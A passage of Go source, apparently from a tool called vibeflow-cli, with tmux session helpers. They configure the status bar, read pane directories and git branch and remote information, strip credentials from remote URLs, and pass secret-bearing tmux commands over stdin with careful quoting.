	// yields entirely on narrow terminals so it never competes with identity.
	statusRight := tmuxWidthAtLeast(statusTierBranch,
		"#[fg=#576574]Ctrl+q:#[fg=#c8d6e5]Menu #[fg=#576574]|#[fg=#576574] Ctrl+\\:#[fg=#c8d6e5]Menu ")

	return map[string]string{
		"status":          "on",
		"status-style":    "fg=#c8d6e5,bg=#0b1929",
		"status-left":     statusLeft,
		"status-right":    statusRight,
		"status-interval": "1",
		// Generous: the value is a FORMAT, and its conditionals expand to far more
		// characters than they render. tmux clips to the real window width anyway.
		"status-left-length":  "400",
		"status-right-length": "60",
	}
}

// GetPaneWorkDir returns the current working directory of the active pane
// in the given tmux session. Used to reconstruct metadata for discovered sessions.
func (tm *TmuxManager) GetPaneWorkDir(sessionName string) string {
	fullName := tm.ensurePrefix(sessionName)
	out, err := tm.run("display-message", "-t", fullName, "-p", "#{pane_current_path}")
	if err != nil {
		return ""
	}
	return strings.TrimSpace(out)
}

// ParseSessionProvider extracts the provider key from a full tmux session name.
// Format: "vibeflow_{provider}-{name}" → provider. Returns "" if not parseable.
func ParseSessionProvider(tmuxName string) string {
	name := strings.TrimPrefix(tmuxName, sessionPrefix)
	if idx := strings.Index(name, "-"); idx > 0 {
		return name[:idx]
	}
	return ""
}

// GetGitBranch returns the current git branch for a directory, or "" when dir
// is not a git repo (or is in detached HEAD).
//
// An empty dir returns "" rather than falling through to git. `git -C ""` does
// NOT error: it operates on the CALLING PROCESS's directory, so an empty dir
// would report vibeflow-cli's own branch as if it were the session's. That is
// silently wrong in exactly the way #4680 is about, so it is refused at the
// source where every caller benefits.
func GetGitBranch(dir string) string {
	if dir == "" {
		return ""
	}
	cmd := exec.Command("git", "-C", dir, "branch", "--show-current")
	out, err := cmd.Output()
	if err != nil {
		return ""
	}
	return strings.TrimSpace(string(out))
}

// GetGitRemoteURL returns the URL of the "origin" remote for dir, or "" when
// dir is empty, not a git repo, or has no origin. Like GetGitBranch, an empty
// dir is refused so vibeflow-cli's own repo is never reported by mistake.
func GetGitRemoteURL(dir string) string {
	if dir == "" {
		return ""
	}
	out, err := exec.Command("git", "-C", dir, "remote", "get-url", "origin").Output()
	if err != nil {
		return ""
	}
	return sanitizeRemoteURL(strings.TrimSpace(string(out)))
}

// sanitizeRemoteURL removes credentials from a git remote URL. The URL goes
// into the agent's init prompt: its command line, the spawn log, the model
// provider and the VibeFlow server. HTTP(S) remotes lose their whole userinfo,
// because a token can be the user part alone (https://TOKEN@host/...). Other
// URL forms (ssh://git@host/...) keep a plain user name but lose any
// password. Query and fragment are dropped. scp-style remotes
// (git@host:org/repo.git) carry no secret and are returned unchanged. A URL
// that can't be parsed is dropped rather than reported raw.
func sanitizeRemoteURL(remote string) string {
	if !strings.Contains(remote, "://") {
		return remote
	}
	u, err := url.Parse(remote)
	if err != nil {
		return ""
	}
	switch {
	case u.User == nil:
	case u.Scheme == "http" || u.Scheme == "https":
		u.User = nil
	default:
		u.User = url.User(u.User.Username()) // keep the user, drop any password
	}
	u.RawQuery, u.Fragment, u.RawFragment, u.ForceQuery = "", "", "", false
	return u.String()
}

// ListSessionNames returns the full tmux names of all vibeflow sessions.
// Useful for passing to Store.Sync() to clean up orphaned metadata.
func (tm *TmuxManager) ListSessionNames() ([]string, error) {
	sessions, err := tm.ListSessions()
	if err != nil {
		return nil, err
	}
	names := make([]string, len(sessions))
	for i, s := range sessions {
		names[i] = s.Name
	}
	return names, nil
}

// runPrivate runs one tmux command whose arguments may carry secrets (session
// env such as MCP_TOKEN). The command is sent on stdin to `source-file -`, so
// the tmux client's argv, which any local user can read from the process table,
// holds no secret (#4603). The server parses it exactly as it would argv.
func (tm *TmuxManager) runPrivate(args ...string) (string, error) {
	out, err := tm.privateCommand(args...).CombinedOutput()
	if msg := strings.TrimSpace(string(out)); err != nil && msg != "" {
		err = fmt.Errorf("%w: %s", err, msg)
	}
	return string(out), err
}

// privateCommand builds the `source-file -` invocation runPrivate executes.
func (tm *TmuxManager) privateCommand(args ...string) *exec.Cmd {
	quoted := make([]string, len(args))
	for i, a := range args {
		quoted[i] = tmuxQuote(a)
	}
	// start-server first: unlike new-session, source-file needs a running
	// server, and the first launch may be on an empty socket.
	cmd := exec.Command("tmux", "-L", tm.socketName, "start-server", ";", "source-file", "-")
	cmd.Stdin = strings.NewReader(strings.Join(quoted, " ") + "\n")
	return cmd
}

// tmuxQuote double-quotes s for tmux's command parser, escaping the characters
// it interprets inside double quotes ($ expands variables) and line breaks,
// which would otherwise end the command.
func tmuxQuote(s string) string {
	return `"` + strings.NewReplacer(`\`, `\\`, `"`, `\"`, `$`, `\$`, "\n", `\n`, "\r", `\r`).Replace(s) + `"`
}

func (tm *TmuxManager) run(args ...string) (string, error) {
	fullArgs := append([]string{"-L", tm.socketName}, args...)
	cmd := exec.Command("tmux", fullArgs...)
	out, err := cmd.CombinedOutput()
	// tmux explains failures in its output; "exit status 1" alone does not.
	if msg := strings.TrimSpace(string(out)); err != nil && msg != "" {
		err = fmt.Errorf("%w: %s", err, msg)
	}
	return string(out), err
}

func atoi(s string) int {
	n := 0
	for _, c := range s {
		if c >= '0' && c <= '9' {
			n = n*10 + int(c-'0')
		}
	}
	return n
}
